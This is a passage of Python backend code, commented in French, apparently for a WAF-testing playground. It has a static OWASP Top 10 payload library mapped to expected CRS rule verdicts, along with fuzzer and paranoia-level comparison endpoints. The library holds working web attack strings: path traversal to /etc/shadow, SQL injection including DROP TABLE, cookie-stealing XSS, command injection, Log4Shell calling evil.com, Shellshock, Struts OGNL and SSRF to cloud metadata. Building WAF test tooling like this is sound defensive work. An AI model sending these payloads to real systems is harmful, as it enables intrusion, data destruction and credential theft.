        shots_total=shots_visible + shots_hidden,
        scenario_results_count=sr_count,
        scenario_versions_count=sv_count,
    )


# ── T-11-B : Librairie payloads ───────────────────────────────────────────────

_PAYLOAD_LIBRARY = {
    "categories": [
        {
            "id": "A01",
            "name": "Broken Access Control",
            "payloads": [
                {
                    "id": "a01-idor-01",
                    "name": "Path traversal /etc/passwd",
                    "value": "../../../etc/passwd",
                    "description": "Traversée de répertoire classique vers /etc/passwd.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930100", "930110"],
                },
                {
                    "id": "a01-idor-02",
                    "name": "Path traversal /etc/shadow via /admin",
                    "value": "/admin/../../../etc/shadow",
                    "description": "Contournement de préfixe /admin pour atteindre /etc/shadow.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930100"],
                },
                {
                    "id": "a01-path-01",
                    "name": "Path traversal /etc/hosts",
                    "value": "../../../../etc/hosts",
                    "description": "Traversée profonde vers /etc/hosts.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930100", "930110"],
                },
                {
                    "id": "a01-path-02",
                    "name": "Path traversal via /api/users",
                    "value": "/api/users/0/../admin",
                    "description": "Traversée de segment via un chemin d'API.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 2,
                    "crs_rules": ["921110"],
                },
                {
                    "id": "a01-path-03",
                    "name": "Path traversal URL-encodé",
                    "value": "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                    "description": "Traversée encodée en URL (%2e%2e%2f = ../).",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930100"],
                },
            ],
        },
        {
            "id": "A02",
            "name": "Cryptographic Failures",
            "payloads": [
                {
                    "id": "a02-secret-01",
                    "name": "Endpoint secret avec token JWT none",
                    "value": "/api/v1/secret?token=eyJhbGciOiJub25lIn0.e30.",
                    "description": "Accès à un endpoint sensible avec token JWT algorithme 'none'.",
                    "expected_crs": "allowed",
                    "min_paranoia_level": 4,
                    "crs_rules": [],
                },
                {
                    "id": "a02-jwt-none-01",
                    "name": "JWT alg:none dans header Authorization",
                    "value": "Bearer eyJhbGciOiJub25lIn0.e30.",
                    "description": "JWT avec algorithme 'none' — bypass de signature.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 3,
                    "crs_rules": ["942260"],
                },
                {
                    "id": "a02-info-01",
                    "name": "Dump credentials via debug endpoint",
                    "value": "/api/debug?dump=credentials",
                    "description": "Paramètre dump=credentials sur un endpoint de debug.",
                    "expected_crs": "allowed",
                    "min_paranoia_level": 4,
                    "crs_rules": [],
                },
            ],
        },
        {
            "id": "A03",
            "name": "Injection",
            "payloads": [
                {
                    "id": "sqli-basic-01",
                    "name": "OR 1=1 basique",
                    "value": "' OR 1=1--",
                    "description": "Injection SQL booléenne classique.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100", "942360"],
                },
                {
                    "id": "sqli-basic-02",
                    "name": "OR 'a'='a'",
                    "value": "' OR 'a'='a",
                    "description": "Injection SQL booléenne avec comparaison de chaînes.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100"],
                },
                {
                    "id": "sqli-union-01",
                    "name": "UNION SELECT",
                    "value": "' UNION SELECT 1,2,3--",
                    "description": "Injection SQL UNION pour extraire des colonnes.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100", "942150"],
                },
                {
                    "id": "sqli-stacked-01",
                    "name": "DROP TABLE stacked query",
                    "value": "'; DROP TABLE users--",
                    "description": "Requête SQL empilée avec DROP TABLE.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100", "942410"],
                },
                {
                    "id": "sqli-encoded-01",
                    "name": "OR 1=1 URL-encodé",
                    "value": "%27%20OR%201%3D1--",
                    "description": "Injection SQL OR 1=1 encodée en URL.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100"],
                },
                {
                    "id": "sqli-encoded-02",
                    "name": "OR '1'='1' encodé avec +",
                    "value": "%27+OR+%271%27%3D%271",
                    "description": "Injection SQL booléenne avec + comme espace.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100"],
                },
                {
                    "id": "sqli-comment-01",
                    "name": "admin'--",
                    "value": "admin'--",
                    "description": "Contournement d'authentification par commentaire SQL.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100"],
                },
                {
                    "id": "sqli-sleep-01",
                    "name": "WAITFOR DELAY (time-based)",
                    "value": "'; WAITFOR DELAY '0:0:5'--",
                    "description": "Injection SQL time-based avec WAITFOR DELAY.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100", "942410"],
                },
                {
                    "id": "xss-basic-01",
                    "name": "XSS <script>alert(1)</script>",
                    "value": "<script>alert(1)</script>",
                    "description": "XSS basique avec balise script.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["941100", "941110"],
                },
                {
                    "id": "xss-attr-01",
                    "name": "XSS via attribut onerror",
                    "value": '"><img src=x onerror=alert(1)>',
                    "description": "XSS par injection d'attribut onerror dans une balise img.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["941100"],
                },
                {
                    "id": "xss-encoded-01",
                    "name": "XSS URL-encodé",
                    "value": "%3Cscript%3Ealert(1)%3C/script%3E",
                    "description": "Balise script encodée en URL.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["941100"],
                },
                {
                    "id": "xss-double-encoded-01",
                    "name": "XSS double-encodé",
                    "value": "%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E",
                    "description": "Balise script double-encodée (% → %25).",
                    "expected_crs": "detected",
                    "min_paranoia_level": 2,
                    "crs_rules": ["941100"],
                },
                {
                    "id": "xss-dom-01",
                    "name": "XSS javascript: URI",
                    "value": "javascript:alert(document.cookie)",
                    "description": "URI javascript: pour XSS DOM-based.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["941110"],
                },
                {
                    "id": "cmd-inject-01",
                    "name": "Command injection ; cat /etc/passwd",
                    "value": "; cat /etc/passwd",
                    "description": "Injection de commande OS via ; cat.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["932100", "932105"],
                },
                {
                    "id": "cmd-inject-02",
                    "name": "Command injection | whoami",
                    "value": "| whoami",
                    "description": "Injection de commande OS via pipe.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["932100"],
                },
            ],
        },
        {
            "id": "A04",
            "name": "Insecure Design",
            "payloads": [
                {
                    "id": "a04-xxe-01",
                    "name": "XXE SYSTEM file:///etc/passwd",
                    "value": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
                    "description": "Injection d'entité XML externe pointant vers /etc/passwd.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["921100", "921110"],
                },
                {
                    "id": "a04-deserial-01",
                    "name": "PHP sérialisation stdClass",
                    "value": 'O:8:"stdClass":1:{s:4:"test";s:4:"data";}',
                    "description": "Objet PHP sérialisé — potentiel vecteur de désérialisation.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 2,
                    "crs_rules": ["944100"],
                },
                {
                    "id": "a04-ssti-01",
                    "name": "SSTI {{7*7}} Jinja2/Twig",
                    "value": "{{7*7}}",
                    "description": "Injection de template côté serveur avec syntaxe Jinja2/Twig.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 2,
                    "crs_rules": ["941200"],
                },
                {
                    "id": "a04-ssti-02",
                    "name": "SSTI ${7*7} EL/Freemarker",
                    "value": "${7*7}",
                    "description": "Injection de template avec syntaxe EL / Freemarker.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 2,
                    "crs_rules": ["941200"],
                },
            ],
        },
        {
            "id": "A05",
            "name": "Security Misconfiguration",
            "payloads": [
                {
                    "id": "a05-dotenv-01",
                    "name": "Accès /.env",
                    "value": "/.env",
                    "description": "Tentative d'accès direct au fichier .env.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930120"],
                },
                {
                    "id": "a05-git-01",
                    "name": "Accès /.git/config",
                    "value": "/.git/config",
                    "description": "Tentative d'accès à la configuration Git exposée.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930130"],
                },
                {
                    "id": "a05-backup-01",
                    "name": "Accès /backup.sql",
                    "value": "/backup.sql",
                    "description": "Tentative d'accès à un fichier de sauvegarde SQL.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930120"],
                },
                {
                    "id": "a05-phpinfo-01",
                    "name": "Accès /phpinfo.php",
                    "value": "/phpinfo.php",
                    "description": "Tentative d'accès à phpinfo() — fuite d'informations.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 2,
                    "crs_rules": ["930120"],
                },
            ],
        },
        {
            "id": "A06",
            "name": "Vulnerable and Outdated Components",
            "payloads": [
                {
                    "id": "a06-log4j-01",
                    "name": "Log4Shell ${jndi:ldap://}",
                    "value": "${jndi:ldap://evil.com/a}",
                    "description": "Exploitation Log4Shell via JNDI lookup.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["944200", "944210"],
                },
                {
                    "id": "a06-shellshock-01",
                    "name": "Shellshock () { :;}; /bin/bash",
                    "value": "() { :;}; /bin/bash -c 'cat /etc/passwd'",
                    "description": "Exploitation Shellshock via fonction bash malformée.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["932100"],
                },
                {
                    "id": "a06-struts-01",
                    "name": "Apache Struts OGNL injection",
                    "value": "%{(#_='multipart/form-data').(#_memberAccess=@ognl.OgnlContext)}",
                    "description": "Injection OGNL Apache Struts — CVE-2017-5638.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["944200"],
                },
            ],
        },
        {
            "id": "A07",
            "name": "Identification and Authentication Failures",
            "payloads": [
                {
                    "id": "a07-auth-bypass-01",
                    "name": "SQL bypass OR '1'='1' AND 'x'='x",
                    "value": "' OR '1'='1' AND 'x'='x",
                    "description": "Contournement d'authentification SQL complexe.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100"],
                },
                {
                    "id": "a07-auth-bypass-02",
                    "name": "SQL bypass admin'#",
                    "value": "admin' #",
                    "description": "Contournement login avec commentaire MySQL.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["942100"],
                },
                {
                    "id": "a07-brute-01",
                    "name": "Brute force admin/admin",
                    "value": "/admin/login?user=admin&pass=admin",
                    "description": "Tentative de brute force basique admin/admin.",
                    "expected_crs": "allowed",
                    "min_paranoia_level": 4,
                    "crs_rules": [],
                },
                {
                    "id": "a07-jwt-tamper-01",
                    "name": "JWT tampered (sub=admin)",
                    "value": "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.",
                    "description": "JWT avec signature manquante — tentative de falsification.",
                    "expected_crs": "allowed",
                    "min_paranoia_level": 4,
                    "crs_rules": [],
                },
            ],
        },
        {
            "id": "A08",
            "name": "Software and Data Integrity Failures",
            "payloads": [
                {
                    "id": "a08-ssrf-01",
                    "name": "SSRF metadata AWS",
                    "value": "http://169.254.169.254/latest/meta-data/",
                    "description": "SSRF vers le metadata endpoint AWS.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["934100", "934110"],
                },
                {
                    "id": "a08-ssrf-02",
                    "name": "SSRF localhost:8080",
                    "value": "http://localhost:8080/internal",
                    "description": "SSRF vers un service interne sur localhost.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["934100"],
                },
                {
                    "id": "a08-ssrf-encoded-01",
                    "name": "SSRF 0177.0.0.1 (octal)",
                    "value": "http://0177.0.0.1/",
                    "description": "SSRF avec adresse IP en notation octale pour bypass.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["934100"],
                },
            ],
        },
        {
            "id": "A09",
            "name": "Security Logging and Monitoring Failures",
            "payloads": [
                {
                    "id": "a09-log-inject-01",
                    "name": "Log injection CRLF Content-Type",
                    "value": "admin%0d%0aContent-Type: text/html",
                    "description": "Injection de log via CRLF pour insérer des en-têtes.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 2,
                    "crs_rules": ["921110"],
                },
                {
                    "id": "a09-log-inject-02",
                    "name": "Log injection Host override",
                    "value": "GET / HTTP/1.1\r\nHost: injected.com",
                    "description": "Injection de requête HTTP complète dans un champ.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 2,
                    "crs_rules": ["921110"],
                },
                {
                    "id": "a09-crlf-01",
                    "name": "CRLF Set-Cookie injection",
                    "value": "/page?id=1%0d%0aSet-Cookie:malicious=1",
                    "description": "Injection CRLF pour forcer un Set-Cookie dans la réponse.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["921110", "921130"],
                },
            ],
        },
        {
            "id": "A10",
            "name": "Server-Side Request Forgery",
            "payloads": [
                {
                    "id": "a10-traversal-01",
                    "name": "Path traversal /api/../../etc/passwd",
                    "value": "/api/../../etc/passwd",
                    "description": "Traversée de répertoire depuis un chemin /api.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930100", "930110"],
                },
                {
                    "id": "a10-traversal-02",
                    "name": "Path traversal %2e%2e encodé",
                    "value": "/api/%2e%2e/%2e%2e/etc/passwd",
                    "description": "Traversée de répertoire avec .. encodés.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["930100"],
                },
                {
                    "id": "a10-open-redirect-01",
                    "name": "Open redirect vers evil.com",
                    "value": "/redirect?url=http://evil.com",
                    "description": "Redirection ouverte vers un domaine externe.",
                    "expected_crs": "allowed",
                    "min_paranoia_level": 4,
                    "crs_rules": [],
                },
                {
                    "id": "a10-host-inject-01",
                    "name": "Host header injection",
                    "value": "evil.com",
                    "description": "Injection du header Host pour SSRF ou cache poisoning.",
                    "expected_crs": "detected",
                    "min_paranoia_level": 3,
                    "crs_rules": ["920272"],
                },
                {
                    "id": "a10-cmd-inject-01",
                    "name": "Command injection basique",
                    "value": "; ls -la",
                    "description": "Injection de commande OS via séparateur ;.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["932100", "932105"],
                },
                {
                    "id": "a10-cmd-inject-02",
                    "name": "Command injection backtick",
                    "value": "`id`",
                    "description": "Exécution de commande via substitution backtick.",
                    "expected_crs": "blocked",
                    "min_paranoia_level": 1,
                    "crs_rules": ["932100", "932110"],
                },
            ],
        },
    ]
}


@router.get("/playground/payloads")
async def get_payloads():
    """Librairie statique de payloads OWASP Top 10."""
    return _PAYLOAD_LIBRARY


# ── T-11-C : Fuzzer Sniper + Pitchfork ───────────────────────────────────────

class FuzzerJobCreate(BaseModel):
    strategy: str = Field(..., pattern="^(sniper|pitchfork)$")
    method: str = Field(..., pattern="^(GET|POST|PUT|DELETE|PATCH)$")
    path: str = Field(..., min_length=1, max_length=2048)
    headers: Optional[dict[str, str]] = None
    body: Optional[str] = None
    positions: list[str]
    payload_lists: list[list[str]]


class FuzzerJobCreatedResponse(BaseModel):
    job_id: str
    shot_count: int


class FuzzerShotOut(BaseModel):
    run_id: str
    payload_index: int
    payload_values: dict[str, str]
    verdict: Optional[str]
    score: Optional[float]
    rules: list[str]
    status: str


class FuzzerJobResultResponse(BaseModel):
    job_id: str
    status: str
    strategy: str
    shot_count: int
    verdict_stats: dict[str, int]
    shots: list[FuzzerShotOut]


import re as _re


def _apply_positions(template: str, positions: list[str], values: list[str]) -> str:
    """Remplace §pos§ par la valeur correspondante dans le template."""
    result = template
    for pos, val in zip(positions, values):
        result = result.replace(f"§{pos}§", val)
    return result


@router.post("/playground/fuzzer/jobs", response_model=FuzzerJobCreatedResponse, status_code=201)
async def create_fuzzer_job(payload: FuzzerJobCreate, db: Session = Depends(get_db)):
    """Crée un job Fuzzer Sniper ou Pitchfork."""
    from backend.api.routers.waf_config import _get_waf_uncertain, _get_waf_ack_volume_path
    _uncertain = _get_waf_uncertain(db, _get_waf_ack_volume_path())
    if _uncertain:
        return _problem(409, f"Config WAF incertaine (COMPENSATION_FAILED op_id={_uncertain.id}). Appliquez une config connue avant d'utiliser le Fuzzer.", "waf-config-uncertain")
    # Validation : template doit contenir au moins un marqueur §xxx§
    all_text = payload.path + (payload.body or "")
    if not _re.search(r"§[^§]+§", all_text):
        return _problem(422, "Template sans marqueur §position§", "validation-error")

    # Validation : limite 100 shots
    if payload.strategy == "sniper":
        shot_count = sum(len(lst) for lst in payload.payload_lists)
    else:  # pitchfork
        if len(payload.positions) != len(payload.payload_lists):
            return _problem(
                422,
                "Pitchfork : nombre de listes ≠ nombre de positions",
                "validation-error",
            )
        for lst in payload.payload_lists:
            if len(lst) == 0:
                return _problem(422, "Pitchfork : une liste est vide", "validation-error")
        shot_count = min(len(lst) for lst in payload.payload_lists)

    if shot_count > 100:
        return _problem(422, "Nombre de shots dépasse la limite (100)", "validation-error")

    adapter_type = _get_active_adapter_type(db)
    campaign = _get_or_create_playground_campaign(db)

    import hashlib as _hashlib

    job = FuzzerJobModel(
        strategy=payload.strategy,
        template_method=payload.method,
        template_path=payload.path,
        template_headers=json.dumps(payload.headers or {}),
        template_body=payload.body,
        positions=json.dumps(payload.positions),
        payload_lists=json.dumps(payload.payload_lists),
        status="PENDING",
    )
    db.add(job)
    db.flush()
    db.refresh(job)

    # Génération des shots
    if payload.strategy == "sniper":
        # 1 position, N payloads
        shots_params: list[tuple[int, dict[str, str]]] = []
        idx = 0
        for pos in payload.positions:
            for plist in payload.payload_lists:
                for pval in plist:
                    shots_params.append((idx, {pos: pval}))
                    idx += 1
    else:
        # pitchfork : zip
        shots_params = []
        for i in range(shot_count):
            vals = {pos: payload.payload_lists[j][i] for j, pos in enumerate(payload.positions)}
            shots_params.append((i, vals))

    actual_shot_count = 0
    for idx, pvals in shots_params:
        # Applique les positions sur path et body
        shot_path = _apply_positions(payload.path, list(pvals.keys()), list(pvals.values()))
        shot_body = _apply_positions(payload.body or "", list(pvals.keys()), list(pvals.values())) or None

        # Merge headers
        shot_headers = dict(payload.headers or {})

        shot_payload_data = json.dumps({
            "method": payload.method,
            "path": shot_path,
            "headers": shot_headers,
            "body": shot_body,
            "fuzzer_job_id": job.id,
            "fuzzer_payload_index": idx,
            "fuzzer_payload_values": pvals,
        })
        content_hash = _hashlib.sha256(shot_payload_data.encode()).hexdigest()

        sv = ScenarioVersionModel(
            scenario_id=str(uuid.uuid4()),
            version="fuzzer",
            content_hash=content_hash,
            category="playground",
            difficulty=None,
            objective=f"Fuzzer shot #{idx}",
            expected_behavior="Résultat WAF",
            payload_data=shot_payload_data,
        )
        db.add(sv)
        db.flush()
        db.refresh(sv)

        run_obj = RunModel(
            campaign_id=campaign.id,
            adapter_type=adapter_type,
            execution_path="A",
            corpus_hash=sv.id,
            status="PENDING",
            fuzzer_job_id=job.id,
        )
        db.add(run_obj)
        db.flush()
        db.refresh(run_obj)

        # Auto-transition PENDING → ADAPTER_READY pour que le runner pick it up
        import os as _os
        _missing = [k for k in (
            "WAF_IMAGE_DIGEST", "TARGET_IMAGE_DIGEST", "SCENARIO_CORPUS_HASH",
            "WAF_ADAPTER_VERSION", "WAF_CRS_VERSION", "RUNTIME_PROFILE",
        ) if not _os.environ.get(k)]
        if not _missing:
            from backend.infrastructure.repositories.run_repository import RunRepository as _RR
            from backend.api.routers.waf_config import read_current_waf_config_data as _rwcd
            _rr = _RR(db)
            try:
                _rr.transition_to_adapter_ready(run_obj.id, config_data=_rwcd())
            except Exception:
                pass

        actual_shot_count += 1

    job.status = "RUNNING"
    db.commit()

    return FuzzerJobCreatedResponse(job_id=job.id, shot_count=actual_shot_count)


@router.get("/playground/fuzzer/jobs/{job_id}", response_model=FuzzerJobResultResponse)
async def get_fuzzer_job(job_id: str, db: Session = Depends(get_db)):
    """Résultats d'un job Fuzzer."""
    job = db.get(FuzzerJobModel, job_id)
    if job is None:
        return _problem(404, f"Job {job_id} introuvable", "not-found")

    runs = db.query(RunModel).filter(RunModel.fuzzer_job_id == job_id).all()

    # Statut global
    statuses = {r.status for r in runs}
    if statuses <= {"COMPLETED", "FAILED"}:
        global_status = "COMPLETED"
    elif statuses & {"PENDING", "ADAPTER_READY", "RUNNING"}:
        global_status = "RUNNING"
    else:
        global_status = "COMPLETED"

    verdict_stats: dict[str, int] = {"blocked": 0, "allowed": 0, "detected": 0, "unknown": 0}
    shots_out: list[FuzzerShotOut] = []

    for run_obj in sorted(runs, key=lambda r: r.created_at):
        # Verdict natif
        native_events = list(db.scalars(
            sa_select(NormalizedEventModel)
            .where(NormalizedEventModel.run_id == run_obj.id)
        ))

        verdict: Optional[str] = None
        rules: list[str] = []
        score: Optional[float] = None

        if native_events:
            has_blocked = any(e.event_type == "request_blocked" for e in native_events)
            any_detection = any(
                e.detection_status == "detected" or e.event_type == "request_blocked"
                for e in native_events
            )
            if has_blocked:
                verdict = "blocked"
            elif any_detection:
                verdict = "detected"
            else:
                verdict = "unknown"
            rules = [e.rule_id_normalized for e in native_events if e.rule_id_normalized]
        else:
            # fallback ScenarioResult
            sr = db.query(ScenarioResultModel).filter(ScenarioResultModel.run_id == run_obj.id).first()
            if sr:
                verdict = sr.waf_decision_observed

        verdict_key = verdict or "unknown"
        if verdict_key not in verdict_stats:
            verdict_key = "unknown"
        verdict_stats[verdict_key] += 1

        # Payload index et valeurs depuis payload_data
        sv = _scenario_version_id_from_run(db, run_obj)
        p = _parse_payload(sv) if sv else {}
        payload_index = p.get("fuzzer_payload_index", 0)
        payload_values = p.get("fuzzer_payload_values", {})

        shots_out.append(FuzzerShotOut(
            run_id=run_obj.id,
            payload_index=payload_index,
            payload_values=payload_values,
            verdict=verdict,
            score=score,
            rules=rules,
            status=run_obj.status,
        ))

    return FuzzerJobResultResponse(
        job_id=job_id,
        status=global_status,
        strategy=job.strategy,
        shot_count=len(runs),
        verdict_stats=verdict_stats,
        shots=shots_out,
    )


@router.delete("/playground/fuzzer/jobs/{job_id}", status_code=200)
async def delete_fuzzer_job(job_id: str, db: Session = Depends(get_db)):
    """Soft delete d'un job Fuzzer (tous les runs → hidden=True)."""
    job = db.get(FuzzerJobModel, job_id)
    if job is None:
        return _problem(404, f"Job {job_id} introuvable", "not-found")

    runs = db.query(RunModel).filter(RunModel.fuzzer_job_id == job_id).all()
    active = [r for r in runs if r.status in {"PENDING", "ADAPTER_READY", "RUNNING"}]
    if active:
        return _problem(409, f"Job {job_id} a {len(active)} run(s) encore actifs", "conflict")

    for r in runs:
        r.hidden = True
    job.status = "DELETED"
    db.commit()
    return {"ok": True}


# ── T-11-D : Comparaison Paranoia Level ──────────────────────────────────────

class PlCompareCreate(BaseModel):
    method: str = Field(..., pattern="^(GET|POST|PUT|DELETE|PATCH)$")
    path: str = Field(..., min_length=1, max_length=2048)
    headers: Optional[dict[str, str]] = None
    body: Optional[str] = None


class PlCompareCreatedResponse(BaseModel):
    pl_compare_id: str


class PlCompareLine(BaseModel):
    pl: int
    verdict: Optional[str]
    score: Optional[float]
    rules: list[str]
    status: str


class PlCompareResultResponse(BaseModel):
    pl_compare_id: str
    status: str
    lines: list[PlCompareLine]


@router.post("/playground/pl-compare", response_model=PlCompareCreatedResponse, status_code=201)
async def create_pl_compare(payload: PlCompareCreate, db: Session = Depends(get_db)):
    """Crée 4 runs (PL 1-4) pour comparer le comportement WAF selon le paranoia level."""
    from backend.api.routers.waf_config import _get_waf_uncertain, _get_waf_ack_volume_path
    _uncertain = _get_waf_uncertain(db, _get_waf_ack_volume_path())
    if _uncertain:
        return _problem(409, f"Config WAF incertaine (COMPENSATION_FAILED op_id={_uncertain.id}). Appliquez une config connue avant d'utiliser PL Compare.", "waf-config-uncertain")
    import hashlib as _hashlib

    pl_compare_id = str(uuid.uuid4())
    adapter_type = _get_active_adapter_type(db)
    campaign = _get_or_create_playground_campaign(db)

    for pl in range(1, 5):
        # Injecte X-WF-PL dans les headers
        shot_headers = dict(payload.headers or {})
        shot_headers["X-WF-PL"] = str(pl)

        shot_payload_data = json.dumps({
            "method": payload.method,
            "path": payload.path,
            "headers": shot_headers,
            "body": payload.body,
            "pl_compare_id": pl_compare_id,
            "pl": pl,
        })
        content_hash = _hashlib.sha256(shot_payload_data.encode()).hexdigest()

        sv = ScenarioVersionModel(
            scenario_id=str(uuid.uuid4()),
            version="pl-compare",
            content_hash=content_hash,
            category="playground",
            difficulty=None,
            objective=f"PL-compare shot PL{pl}",
            expected_behavior="Résultat WAF PL comparaison",
            payload_data=shot_payload_data,
        )
        db.add(sv)
        db.flush()
        db.refresh(sv)

        run_obj = RunModel(
            campaign_id=campaign.id,
            adapter_type=adapter_type,
            execution_path="A",
            corpus_hash=sv.id,
            status="PENDING",
        )
        db.add(run_obj)
        db.flush()
        db.refresh(run_obj)

        # Auto-transition PENDING → ADAPTER_READY pour que le runner pick it up
        import os as _os
        _missing = [k for k in (
            "WAF_IMAGE_DIGEST", "TARGET_IMAGE_DIGEST", "SCENARIO_CORPUS_HASH",
            "WAF_ADAPTER_VERSION", "WAF_CRS_VERSION", "RUNTIME_PROFILE",
        ) if not _os.environ.get(k)]
        if not _missing:
            from backend.infrastructure.repositories.run_repository import RunRepository as _RR
            from backend.api.routers.waf_config import read_current_waf_config_data as _rwcd
            _rr = _RR(db)
            try:
                _rr.transition_to_adapter_ready(run_obj.id, config_data=_rwcd())
            except Exception:
                pass

    db.commit()
    return PlCompareCreatedResponse(pl_compare_id=pl_compare_id)


@router.get("/playground/pl-compare/{pl_compare_id}", response_model=PlCompareResultResponse)
async def get_pl_compare(pl_compare_id: str, db: Session = Depends(get_db)):
    """Résultats de la comparaison PL1→4."""
    # Cherche les ScenarioVersions avec ce pl_compare_id dans payload_data
    sv_rows = db.query(ScenarioVersionModel).filter(
        ScenarioVersionModel.payload_data.like(f'%"pl_compare_id": "{pl_compare_id}"%')
    ).all()

    # Fallback : certains JSON n'ont pas d'espace après :
    if not sv_rows:
        sv_rows = db.query(ScenarioVersionModel).filter(
            ScenarioVersionModel.payload_data.like(f'%"pl_compare_id":"{pl_compare_id}"%')
        ).all()

    if not sv_rows:
        return _problem(404, f"pl_compare_id {pl_compare_id} introuvable", "not-found")

    lines: list[PlCompareLine] = []
    all_statuses = []

    for sv in sorted(sv_rows, key=lambda s: _parse_payload(s).get("pl", 0)):
        p = _parse_payload(sv)
        pl = p.get("pl", 0)

        # Trouver le Run correspondant
        run_obj = db.query(RunModel).filter(RunModel.corpus_hash == sv.id).first()
        if run_obj is None:
            lines.append(PlCompareLine(pl=pl, verdict=None, score=None, rules=[], status="NOT_FOUND"))
            continue

        all_statuses.append(run_obj.status)

        native_events = list(db.scalars(
            sa_select(NormalizedEventModel)
            .where(NormalizedEventModel.run_id == run_obj.id)
        ))

        verdict: Optional[str] = None
        rules: list[str] = []
        score: Optional[float] = None

        if native_events:
            has_blocked = any(e.event_type == "request_blocked" for e in native_events)
            any_detection = any(
                e.detection_status == "detected" or e.event_type == "request_blocked"
                for e in native_events
            )
            if has_blocked:
                verdict = "blocked"
            elif any_detection:
                verdict = "detected"
            else:
                verdict = "unknown"
            rules = [e.rule_id_normalized for e in native_events if e.rule_id_normalized]
        else:
            sr = db.query(ScenarioResultModel).filter(ScenarioResultModel.run_id == run_obj.id).first()
            if sr:
                verdict = sr.waf_decision_observed

        lines.append(PlCompareLine(
            pl=pl,
            verdict=verdict,
            score=score,
            rules=rules,
            status=run_obj.status,
        ))

    statuses_set = set(all_statuses)
    if statuses_set <= {"COMPLETED", "FAILED"}:
        global_status = "COMPLETED"
    else:
        global_status = "RUNNING"

    return PlCompareResultResponse(
        pl_compare_id=pl_compare_id,
        status=global_status,
        lines=lines,
    )
